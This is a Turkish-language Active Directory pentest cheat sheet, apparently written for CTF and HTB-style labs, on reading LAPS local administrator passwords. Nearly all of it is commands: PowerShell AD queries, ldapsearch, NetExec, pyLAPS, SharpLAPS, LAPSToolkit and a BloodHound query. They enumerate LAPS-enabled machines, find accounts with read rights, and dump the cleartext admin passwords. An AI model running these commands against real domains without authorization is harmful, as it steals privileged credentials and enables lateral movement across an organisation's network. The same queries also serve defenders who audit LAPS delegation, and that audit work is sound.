# LAPS (Local Administrator Password Solution)

## LAPS Etkin Bilgisayarlar

```powershell
Get-ADObject -SearchBase (Get-ADRootDSE).schemaNamingContext -Filter {name -like "ms-Mcs-AdmPwd"}
Get-ADOrganizationalUnit -Filter * | Get-ObjectAcl | Where-Object {$_.ObjectType -eq "Object-Guid-of-LAPS"}

Get-DomainComputer -Properties ms-Mcs-AdmPwdExpirationTime | Where-Object {$_.ms-Mcs-AdmPwdExpirationTime -ne $null} | Select-Object name, distinguishedname
```

## Okuma İzinleri

```powershell
Get-DomaintObjectAcl -Identity "OU=Workstations,DC=domain,DC=local" | Where-Object {$_.ObjectType -eq "Object-Guid-of-LAPS-Attribute"}
```

## PowerShell ile LAPS Parolalarını Çekme

```powershell
Import-Module ActiveDirectory

# Legacy LAPS (tüm bilgisayarlar)
Get-ADComputer -Filter 'ms-Mcs-AdmPwd -like "*"' -Properties ms-Mcs-AdmPwd, ms-Mcs-AdmPwdExpirationTime | Select-Object Name, ms-Mcs-AdmPwd

# Legacy LAPS (belirli bir bilgisayar)
Get-ADComputer -Identity "BILGISAYAR_ADI" -Properties ms-Mcs-AdmPwd | Select-Object ms-Mcs-AdmPwd

# Windows LAPS (yeni)
Get-ADComputer -Filter * -Properties msLAPS-Password | Select-Object Name, msLAPS-Password

# AdmPwd.PS modülü ile (LAPS Reader)
get-admpwdpassword -computername dc01 | Select password
```

## Araçlarla LAPS Parolalarını Çekme

### SharpLAPS (Windows)

```powershell
# Komut satırından çalıştırma
.\SharpLAPS.exe --outformat table
```

### NetExec (Linux)

```bash
# NetExec (nxc) aracılığıyla LAPS parolalarını çekme
nxc ldap <Domain_Controller_IP> -u 'user' -p 'password' --module laps
```

### pyLAPS (Linux)

```bash
git clone https://github.com/p0dalirius/pyLAPS
cd pyLAPS

python3 pyLAPS.py --action get -d "domain.htb" -u "kullanici" -p "parola" --dc-ip <DC_IP>

export KRB5CCNAME=legacyy.ccache
python3 pyLAPS.py --action get -d "domain.htb" -u "kullanici" -k --no-pass --dc-ip <DC_IP>
```

### LDAP (`ldapsearch`)

```bash
# Legacy LAPS
ldapsearch -x -H ldap://<DC_IP> -D "kullanici@domain.htb" -w 'parola' \
  -b "DC=domain,DC=htb" "(objectClass=computer)" ms-Mcs-AdmPwd

# Windows LAPS (yeni)
ldapsearch -x -H ldap://<DC_IP> -D "kullanici@domain.htb" -w 'parola' \
  -b "DC=domain,DC=htb" "(objectClass=computer)" msLAPS-Password
```

## LAPSToolkit

```powershell
Import-Module ./LAPSToolkit.ps1

# Tüm LAPS parolaları
Get-LAPSComputers

# LAPS parolalarını okuma yetkisi olan grupları bulma
Find-LAPSDelegatedGroups

# Belirli bir kullanıcının hangi bilgisayarların parolasını okuyabileceğini kontrol etme
Get-LAPSUserPerms -UserName "testuser"
```

## BloodHound

```cypher
MATCH p=(u:User)-[:AllExtendedRights|:ReadLAPSPassword*1..]->(c:Computer) RETURN p
```
